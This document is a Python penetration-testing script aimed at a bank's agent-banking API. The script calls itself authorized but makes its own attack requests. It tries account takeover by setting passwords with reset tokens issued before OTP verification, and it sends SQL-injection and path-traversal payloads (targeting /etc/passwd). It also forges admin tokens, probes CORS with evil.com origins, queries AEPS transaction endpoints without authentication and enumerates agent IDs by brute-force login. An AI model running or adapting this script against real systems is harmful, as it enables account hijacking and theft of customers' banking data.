#!/usr/bin/env python3
"""Comprehensive VAPT - bcbf.vulnerable.bank.in
Authorized Assessment - Vulnerable Co-Operative Urban Bank Ltd"""
import requests, urllib3, time, json, itertools
from datetime import datetime
urllib3.disable_warnings()

BASE = "https://bcbf.vulnerable.bank.in"
EVD = "evidence/38_vapt_comprehensive.txt"

HDR = {
    "Content-Type": "application/x-www-form-urlencoded",
    "X-Real-IP": "0.0.0.0",
    "X-Requested-With": "0.0.0.0",
    "Authorization": "",
    "X-channel": "M",
    "X-Mobile-Version": "1000",
    "X-Mobile-Platform": "android",
}

lines = []
def log(m): lines.append(m); print(m)
findings = []
total = 0

def req(method, url, **kwargs):
    global total
    total += 1
    kwargs.setdefault("timeout", 15)
    kwargs.setdefault("verify", False)
    try:
        r = requests.request(method, url, **kwargs)
        return r
    except Exception as e:
        return None

log("=" * 80)
log("EVIDENCE #38 - COMPREHENSIVE VAPT")
log("bcbf.vulnerable.bank.in - Full Penetration Test")
log("=" * 80)
log(f"Date: {datetime.now().isoformat()}")
log(f"Target: {BASE}")
log(f"Authorization: Written permission from client")
log("")

sess = requests.Session()
sess.verify = False

# ================================================================
# PHASE 1: FIRST PASSWORD SET FLOW EXPLOITATION
# ================================================================
log("[PHASE 1] First Password Set Flow - Account Takeover Attempt")
log("-" * 60)
log("IDs with 'First Password not set': 1, 14, 100005, 100011")
log("Source code: forgotPasswordController.js shows setPassword.html flow")
log("The forgot_password_otp returns token BEFORE OTP verification")
log("")

# Step 1: Hit forgot_password_otp to get token
log("--- Step 1: Requesting token via forgot_password_otp ---")
for cid in ["1", "14", "100005", "100011"]:
    # Try with various mobile numbers including empty/bypass
    for mob in ["9999999999", "' OR '1'='1", "0000000000"]:
        data = {"customerId": cid, "mobile": mob, "channel": "M"}
        r = req("POST", f"{BASE}/bcbf_app/customer/forgot_password_otp", data=data, headers=HDR)
        if r:
            body = r.text[:600]
            log(f"  ID={cid} mobile={mob[:20]} -> HTTP {r.status_code}")
            try:
                j = json.loads(r.text)
                msg = j.get("response_message", "")
                results = j.get("results", [])
                if results:
                    log(f"    [!!!] RESULTS RETURNED: {json.dumps(results)[:300]}")
                    token = results[0].get("token", "") if results else ""
                    uid = results[0].get("id", "") if results else ""
                    if token:
                        log(f"    TOKEN: {token}")
                        log(f"    ID: {uid}")
                        findings.append(f"CRITICAL: Token obtained for ID={cid}: {token[:50]}")

                        # Step 2: Try to set password with this token
                        log(f"    --- Attempting password set with token ---")
                        set_hdr = dict(HDR)
                        set_hdr["Authorization"] = token
                        for ep in ["/bcbf_app/customer/change_password",
                                   "/bcbf_app/customer/set_password",
                                   "/bcbf_app/customer/reset_password",
                                   "/bcbf_app/bc/set_first_password"]:
                            set_data = {
                                "customerId": cid,
                                "newPassword": "PentestProbe2026!",
                                "confirmPassword": "PentestProbe2026!",
                                "channel": "M",
                            }
                            r2 = req("POST", f"{BASE}{ep}", data=set_data, headers=set_hdr)
                            if r2:
                                log(f"    POST {ep} -> HTTP {r2.status_code}: {r2.text[:200]}")
                                if r2.status_code == 200 and '"response_code":1' in r2.text:
                                    findings.append(f"CRITICAL: PASSWORD SET WITHOUT OTP for ID={cid} via {ep}")
                            time.sleep(0.3)
                else:
                    log(f"    msg: {msg[:200]}")
            except:
                log(f"    Raw: {body[:200]}")
        time.sleep(0.3)

# ================================================================
# PHASE 2: CUG ALTERNATE ENVIRONMENT
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 2] CUG Alternate Environment Testing")
log("-" * 60)
log("Source code reveals /bcbf_app_cug/ path in app.js:13")
log("")

cug_endpoints = [
    "/bcbf_app_cug/bc/login",
    "/bcbf_app_cug/bc/get-wadh",
    "/bcbf_app_cug/customer/forgot_password_otp",
    "/bcbf_app_cug/customer/logout",
    "/bcbf_app_cug/customer/change_password",
    "/bcbf_app_cug/bc/account-details",
    "/bcbf_app_cug/bc/admin/get_app_configuration",
    "/bcbf_app_cug/bc/admin/register_agent",
    "/bcbf_app_cug/aeps/txn-mantra",
]

for ep in cug_endpoints:
    r = req("GET", f"{BASE}{ep}", headers=HDR)
    if r:
        status = r.status_code
        body = r.text[:300].replace("\n", " ")
        tag = ""
        if status == 200:
            tag = " *** ACCESSIBLE ***"
            findings.append(f"HIGH: CUG endpoint accessible: {ep} -> HTTP {status}")
        elif status != 404:
            tag = f" [!] {status}"
        log(f"  [{status}]{tag} GET {ep}")
        if status != 404:
            log(f"    {body[:200]}")
    time.sleep(0.3)

# Also test CUG login with known agent IDs
log("\n--- CUG Login Testing ---")
for cid in ["2", "3", "4"]:
    data = {"customerId": cid, "password": cid, "isEncrypted": "0",
            "channel": "M", "customerIdEncy": "NA", "deviceXMLData": ""}
    r = req("POST", f"{BASE}/bcbf_app_cug/bc/login", data=data, headers=HDR)
    if r:
        log(f"  CUG login ID={cid}:{cid} -> HTTP {r.status_code}: {r.text[:200]}")
        if r.status_code == 200 and '"response_code":1' in r.text:
            findings.append(f"CRITICAL: CUG login successful with {cid}:{cid}")
    time.sleep(0.3)

# ================================================================
# PHASE 3: HTTP METHOD TESTING
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 3] HTTP Method Testing (PUT/DELETE/PATCH/OPTIONS/TRACE)")
log("-" * 60)

method_endpoints = [
    "/bcbf_app/bc/login",
    "/bcbf_app/bc/get-wadh",
    "/bcbf_app/bc/account-details",
    "/bcbf_app/customer/forgot_password_otp",
    "/bcbf_app/customer/change_password",
    "/bcbf_app/bc/admin/register_agent",
    "/bcbf_app/bc/perform-txn",
]

for ep in method_endpoints:
    for method in ["OPTIONS", "PUT", "DELETE", "PATCH", "TRACE"]:
        r = req(method, f"{BASE}{ep}", headers=HDR)
        if r:
            status = r.status_code
            if status not in [400, 404, 405, 501]:
                tag = " *** ALLOWED ***" if status == 200 else f" [{status}]"
                log(f"  {method} {ep} -> HTTP {status}{tag}")
                if status == 200:
                    log(f"    {r.text[:200]}")
                    # Check for CORS headers
                    cors = r.headers.get("Access-Control-Allow-Origin", "")
                    methods = r.headers.get("Access-Control-Allow-Methods", "")
                    if cors:
                        log(f"    CORS Origin: {cors}")
                        findings.append(f"MEDIUM: CORS header on {ep}: {cors}")
                    if methods:
                        log(f"    CORS Methods: {methods}")
                    findings.append(f"MEDIUM: {method} allowed on {ep}")
        time.sleep(0.2)

# ================================================================
# PHASE 4: DIRECTORY / PATH ENUMERATION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 4] Directory & Path Enumeration")
log("-" * 60)

dir_paths = [
    # Admin panels
    "/admin", "/admin/", "/administrator",
    "/bcbf/admin/", "/bcbf_app/admin/",
    "/manager/", "/console/", "/dashboard/",
    # Config / debug
    "/actuator", "/actuator/health", "/actuator/env", "/actuator/info",
    "/actuator/mappings", "/actuator/beans", "/actuator/configprops",
    "/health", "/info", "/env", "/metrics",
    "/swagger-ui.html", "/swagger-ui/", "/api-docs", "/v2/api-docs", "/v3/api-docs",
    "/graphql", "/graphiql",
    # Play Framework specific
    "/@documentation", "/@api", "/@tasks",
    "/conf/application.conf", "/conf/routes",
    # Java / Server
    "/WEB-INF/web.xml", "/META-INF/", "/META-INF/MANIFEST.MF",
    "/server-status", "/server-info",
    # Common files
    "/robots.txt", "/sitemap.xml", "/.env", "/.git/config",
    "/.git/HEAD", "/.svn/entries", "/.DS_Store",
    "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/favicon.ico", "/web.config",
    # Backup files
    "/bcbf_app.bak", "/bcbf.zip", "/backup.zip", "/db.sql",
    "/bcbf_app/bc/login.bak", "/bcbf/login_bc.html.bak",
    # Alternate app paths
    "/bcbf_app/", "/bcbf_app/bc/", "/bcbf_app/aeps/",
    "/bcbf_app/fin/", "/bcbf_app/customer/",
    "/dds/", "/dds/api/",
    # Hidden API endpoints
    "/bcbf_app/bc/test", "/bcbf_app/bc/debug",
    "/bcbf_app/bc/admin/test", "/bcbf_app/bc/status",
    "/bcbf_app/bc/health", "/bcbf_app/bc/version",
    "/bcbf_app/bc/info", "/bcbf_app/bc/config",
]

for path in dir_paths:
    r = req("GET", f"{BASE}{path}", headers={"User-Agent": "Mozilla/5.0"})
    if r:
        status = r.status_code
        size = len(r.text)
        ct = r.headers.get("Content-Type", "")

        if status == 200 and size > 0:
            body = r.text[:300].replace("\n", " ")
            log(f"  [200] {path} ({size} bytes, {ct[:30]})")
            log(f"    {body[:200]}")

            if any(k in path for k in [".env", ".git", "web.xml", "application.conf",
                                         "actuator", "swagger", "graphql", "WEB-INF"]):
                findings.append(f"CRITICAL: Sensitive path accessible: {path} ({size} bytes)")
            elif path not in ["/favicon.ico", "/robots.txt"]:
                findings.append(f"MEDIUM: Path accessible: {path} ({size} bytes)")

        elif status in [301, 302, 303]:
            loc = r.headers.get("Location", "")
            log(f"  [{status}] {path} -> {loc}")
        elif status == 403:
            log(f"  [403] {path} (exists but forbidden)")
            findings.append(f"LOW: Path exists but forbidden: {path}")
    time.sleep(0.2)

# ================================================================
# PHASE 5: CORS MISCONFIGURATION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 5] CORS Misconfiguration Testing")
log("-" * 60)

cors_tests = [
    ("https://evil.com", "External domain"),
    ("https://attacker.vulnerable.bank.in", "Subdomain spoofing"),
    ("null", "Null origin"),
    ("https://vulnerable.bank.in.evil.com", "Domain suffix attack"),
]

cors_endpoints = ["/bcbf_app/bc/login", "/bcbf_app/bc/get-wadh",
                  "/bcbf_app/customer/forgot_password_otp",
                  "/bcbf_app/bc/account-details"]

for ep in cors_endpoints:
    for origin, desc in cors_tests:
        h = dict(HDR)
        h["Origin"] = origin
        r = req("GET", f"{BASE}{ep}", headers=h)
        if r:
            acao = r.headers.get("Access-Control-Allow-Origin", "")
            acac = r.headers.get("Access-Control-Allow-Credentials", "")
            if acao:
                log(f"  {ep} Origin={origin}")
                log(f"    ACAO: {acao}, ACAC: {acac}")
                if acao == "*" or acao == origin:
                    findings.append(f"HIGH: CORS reflects origin on {ep}: {origin} -> {acao}")
        time.sleep(0.2)

# ================================================================
# PHASE 6: PATH TRAVERSAL ON NGINX
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 6] Path Traversal on nginx 1.8.1")
log("-" * 60)

traversal_payloads = [
    "/bcbf_app/bc/../../../etc/passwd",
    "/bcbf_app/bc/..%2f..%2f..%2fetc/passwd",
    "/bcbf_app/bc/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "/bcbf_app/bc/....//....//....//etc/passwd",
    "/bcbf/controllers/..%2f..%2f..%2fetc%2fpasswd",
    "/bcbf/%2e%2e/etc/passwd",
    "/bcbf_app/bc/login/..;/admin/",
    "/bcbf_app/bc/;/admin/get_app_configuration",
    "//bcbf_app/bc/get-wadh",
    "/./bcbf_app/bc/get-wadh",
    "/bcbf_app/bc/get-wadh%00.html",
    "/bcbf_app/bc/get-wadh;.js",
    "/bcbf_app%00/bc/login",
]

for path in traversal_payloads:
    r = req("GET", f"{BASE}{path}")
    if r:
        status = r.status_code
        body = r.text[:300].replace("\n", " ")
        has_sensitive = any(k in body.lower() for k in ["root:", "bin/bash", "/home/",
                                                          "password", "jdbc:", "db.url"])
        tag = ""
        if has_sensitive:
            tag = " *** SENSITIVE DATA ***"
            findings.append(f"CRITICAL: Path traversal data leak: {path}")
        elif status == 200 and "response_code" in body:
            tag = " [200 with data]"
        log(f"  [{status}]{tag} {path}")
        if status == 200 or has_sensitive:
            log(f"    {body[:200]}")
    time.sleep(0.2)

# ================================================================
# PHASE 7: SESSION FIXATION / TOKEN MANIPULATION
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 7] Session & Token Manipulation")
log("-" * 60)

# Test if server accepts crafted tokens
token_tests = [
    ("", "Empty token"),
    ("null", "Null string"),
    ("undefined", "Undefined string"),
    ("0", "Zero"),
    ("1", "One"),
    ("admin", "admin string"),
    ("AAAA" * 10, "40 A's"),
    ("eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.test", "Fake JWT admin"),
    ("Bearer admin", "Bearer admin"),
]

for token, desc in token_tests:
    h = dict(HDR)
    h["Authorization"] = token
    r = req("GET", f"{BASE}/bcbf_app/bc/account-details",
            params={"accountNo": "1", "customerId": "1"}, headers=h)
    if r:
        body = r.text[:300].replace("\n", " ")
        # Check if we get past session check
        if r.status_code == 200 and "response_code" in body:
            try:
                j = json.loads(r.text)
                rc = j.get("response_code", -99)
                msg = j.get("response_message", "")
                if rc == 1:
                    log(f"  [!!!] TOKEN ACCEPTED: {desc} -> response_code=1")
                    findings.append(f"CRITICAL: Fake token accepted: {desc}")
                elif rc != -1:  # Not session timeout
                    log(f"  [!] UNUSUAL: {desc} -> rc={rc} msg={msg[:100]}")
                    findings.append(f"HIGH: Unusual response with token {desc}: rc={rc}")
            except:
                pass
    time.sleep(0.3)

# ================================================================
# PHASE 8: RESPONSE HEADER ANALYSIS
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 8] Security Headers Analysis")
log("-" * 60)

r = req("GET", f"{BASE}/bcbf/login_bc.html")
if r:
    log(f"  Target: {BASE}/bcbf/login_bc.html (HTTP {r.status_code})")
    log(f"  Response headers:")
    for k, v in r.headers.items():
        log(f"    {k}: {v}")

    missing = []
    headers_check = {
        "Strict-Transport-Security": "HSTS",
        "X-Content-Type-Options": "X-Content-Type-Options",
        "X-Frame-Options": "Clickjacking protection",
        "Content-Security-Policy": "CSP",
        "X-XSS-Protection": "XSS Protection",
        "Referrer-Policy": "Referrer Policy",
        "Permissions-Policy": "Permissions Policy",
    }

    log(f"\n  Security header check:")
    for header, desc in headers_check.items():
        val = r.headers.get(header, "")
        if val:
            log(f"    [+] {header}: {val}")
        else:
            log(f"    [-] MISSING: {header} ({desc})")
            missing.append(header)
            findings.append(f"MEDIUM: Missing security header: {header}")

    # Check for server info leak
    server = r.headers.get("Server", "")
    if server:
        log(f"\n  Server header: {server}")
        findings.append(f"LOW: Server version disclosed: {server}")

# ================================================================
# PHASE 9: SSL/TLS QUICK CHECK
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 9] SSL/TLS Quick Assessment")
log("-" * 60)

import ssl, socket
try:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection(("bcbf.vulnerable.bank.in", 443), timeout=10) as sock:
        with ctx.wrap_socket(sock, server_hostname="bcbf.vulnerable.bank.in") as ssock:
            cert = ssock.getpeercert(binary_form=False)
            protocol = ssock.version()
            cipher = ssock.cipher()
            log(f"  Protocol: {protocol}")
            log(f"  Cipher: {cipher}")
            if cert:
                log(f"  Subject: {cert.get('subject', 'N/A')}")
                log(f"  Issuer: {cert.get('issuer', 'N/A')}")
                log(f"  Not After: {cert.get('notAfter', 'N/A')}")
                san = cert.get("subjectAltName", [])
                if san:
                    log(f"  SANs: {san}")
except Exception as e:
    log(f"  SSL check error: {str(e)[:200]}")

# Test old protocols
for proto_name, proto_const in [("TLSv1.0", ssl.PROTOCOL_TLSv1 if hasattr(ssl, 'PROTOCOL_TLSv1') else None),
                                  ("TLSv1.1", ssl.PROTOCOL_TLSv1_1 if hasattr(ssl, 'PROTOCOL_TLSv1_1') else None)]:
    if proto_const:
        try:
            ctx2 = ssl.SSLContext(proto_const)
            ctx2.check_hostname = False
            ctx2.verify_mode = ssl.CERT_NONE
            with socket.create_connection(("bcbf.vulnerable.bank.in", 443), timeout=5) as sock:
                with ctx2.wrap_socket(sock) as ssock:
                    log(f"  [!] {proto_name} SUPPORTED (should be disabled)")
                    findings.append(f"MEDIUM: Deprecated {proto_name} supported")
        except:
            log(f"  [+] {proto_name} properly disabled")

# ================================================================
# PHASE 10: RACE CONDITION ON OTP / PASSWORD RESET
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 10] Race Condition Testing on forgot_password_otp")
log("-" * 60)
log("Sending 10 concurrent requests to test for race conditions")

import concurrent.futures

def race_forgot(cid):
    s = requests.Session()
    s.verify = False
    data = {"customerId": str(cid), "mobile": "9999999999", "channel": "M"}
    r = s.post(f"{BASE}/bcbf_app/customer/forgot_password_otp", headers=HDR, data=data, timeout=15)
    return r.status_code, r.text[:200]

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    futures = {executor.submit(race_forgot, 5): i for i in range(10)}
    results = []
    for f in concurrent.futures.as_completed(futures):
        try:
            status, body = f.result()
            results.append((status, body))
        except Exception as e:
            results.append((0, str(e)[:100]))

unique_responses = set(r[1][:100] for r in results)
log(f"  10 concurrent requests for ID=5:")
log(f"  Unique responses: {len(unique_responses)}")
for i, (status, body) in enumerate(results):
    log(f"    [{i+1}] HTTP {status}: {body[:150]}")
if len(unique_responses) > 1:
    findings.append("MEDIUM: Race condition - different responses to concurrent forgot_password requests")

# ================================================================
# PHASE 11: AEPS ENDPOINT TESTING
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 11] AEPS Endpoint Enumeration")
log("-" * 60)

aeps_endpoints = [
    ("GET", "/bcbf_app/aeps/get-txn-list", {"customerId": "1"}),
    ("GET", "/bcbf_app/aeps/get-txn-list", {"agentCode": "001"}),
    ("GET", "/bcbf_app/aeps/get-bc-txn", {"customerId": "1"}),
    ("GET", "/bcbf_app/aeps/get-txn-flag", {"customerId": "1"}),
    ("GET", "/bcbf_app/aeps/get-invoice-details", {"rrn": "999999999999"}),
    ("POST", "/bcbf_app/aeps/txn-mantra", {"amount": "0", "apc": "31", "channel": "M"}),
    ("GET", "/bcbf_app/bc/aeps_flag_otp", {}),
    ("POST", "/bcbf_app/bc/confirm_aeps_flag_modification", {"customerId": "1"}),
]

for method, path, params in aeps_endpoints:
    if method == "GET":
        r = req("GET", f"{BASE}{path}", params=params, headers=HDR)
    else:
        r = req("POST", f"{BASE}{path}", data=params, headers=HDR)
    if r:
        status = r.status_code
        body = r.text[:300].replace("\n", " ")
        tag = ""
        if status == 200 and "response_code" in body:
            try:
                j = json.loads(r.text)
                rc = j.get("response_code", -99)
                if rc == 1:
                    tag = " *** DATA RETURNED ***"
                    findings.append(f"CRITICAL: AEPS endpoint returns data unauth: {path}")
                elif rc not in [-1, 0]:
                    tag = f" [rc={rc}]"
            except:
                pass
        log(f"  [{status}]{tag} {method} {path}")
        if status != 404:
            log(f"    {body[:200]}")
    time.sleep(0.3)

# ================================================================
# PHASE 12: MASS AGENT ENUMERATION (extended range)
# ================================================================
log(f"\n{'=' * 80}")
log("[PHASE 12] Extended BC Agent Enumeration (51-200)")
log("-" * 60)

agent_count = 0
for cid in range(51, 201):
    data = {"customerId": str(cid), "password": "PROBE", "isEncrypted": "0",
            "channel": "M", "customerIdEncy": "NA", "deviceXMLData": ""}
    r = req("POST", f"{BASE}/bcbf_app/bc/login", data=data, headers=HDR)
    if r and r.status_code == 200:
        try:
            j = json.loads(r.text)
            msg = j.get("response_message", "")
            if "Invalid Credentials" in msg:
                agent_count += 1
                if cid <= 60 or cid % 20 == 0:  # Log sample
                    log(f"  [AGENT] ID={cid}: BC Agent confirmed")
            elif "not register" not in msg and "valid customer" not in msg.lower():
                log(f"  [?] ID={cid}: {msg[:100]}")
        except:
            pass
    time.sleep(0.15)

log(f"\n  BC Agents found in range 51-200: {agent_count}")
findings.append(f"HIGH: {agent_count} additional BC Agents found in range 51-200")

# ================================================================
# SUMMARY
# ================================================================
log(f"\n{'=' * 80}")
log("SUMMARY")
log("=" * 80)
log(f"Total requests: {total}")
log(f"Total findings: {len(findings)}")

critical = [f for f in findings if "CRITICAL" in f]
high = [f for f in findings if "HIGH" in f]
medium = [f for f in findings if "MEDIUM" in f]
low = [f for f in findings if "LOW" in f]

if critical:
    log(f"\nCRITICAL ({len(critical)}):")
    for f in critical: log(f"  {f}")
if high:
    log(f"\nHIGH ({len(high)}):")
    for f in high: log(f"  {f}")
if medium:
    log(f"\nMEDIUM ({len(medium)}):")
    for f in medium: log(f"  {f}")
if low:
    log(f"\nLOW ({len(low)}):")
    for f in low: log(f"  {f}")

if not findings:
    log("\nNo additional findings from comprehensive VAPT.")
log("=" * 80)

with open(EVD, "w") as f:
    f.write("\n".join(lines))
print(f"\n[+] Saved to {EVD}")
